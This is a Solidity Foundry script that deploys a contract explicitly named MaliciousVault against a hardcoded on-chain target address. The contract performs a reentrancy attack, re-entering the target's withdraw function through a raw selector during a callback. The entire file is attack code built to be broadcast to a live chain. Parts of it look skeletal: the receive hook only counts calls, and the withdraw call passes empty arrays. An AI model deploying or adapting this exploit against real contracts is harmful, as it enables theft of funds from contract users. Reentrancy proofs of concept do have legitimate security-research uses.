// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";

/**
 * @title DeployVault
 * @notice Deploys malicious vault contract
 */
contract DeployVault is Script {
    address constant TARGET = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("Deploying malicious vault...");
        MaliciousVault maliciousVault = new MaliciousVault(TARGET);
        console.log("Malicious vault deployed at:", address(maliciousVault));
        console.log("Target contract:", TARGET);
        
        vm.stopBroadcast();
    }
}

contract MaliciousVault {
    address public target;
    uint256 public reentrancyCount;
    bool private attacking;
    
    constructor(address _target) {
        target = _target;
    }
    
    function withdrawCallback() external {
        if (!attacking && msg.sender == target) {
            attacking = true;
            reentrancyCount++;
            
            // Reenter singleDirectMultiVaultWithdraw
            bytes memory callData = abi.encodeWithSelector(
                0x2c1c0ba4,
                abi.encode(
                    new uint256[](0),
                    new uint256[](0),
                    new uint256[](0),
                    new uint256[](0),
                    new bytes(0),
                    new bytes(0),
                    new bool[](0),
                    new bool[](0),
                    address(this),
                    address(0),
                    new bytes(0)
                )
            );
            
            (bool success, ) = target.call(callData);
            require(success, "Reentrancy call failed");
            
            attacking = false;
        }
    }
    
    receive() external payable {
        if (attacking && reentrancyCount < 10) {
            reentrancyCount++;
        }
    }
}







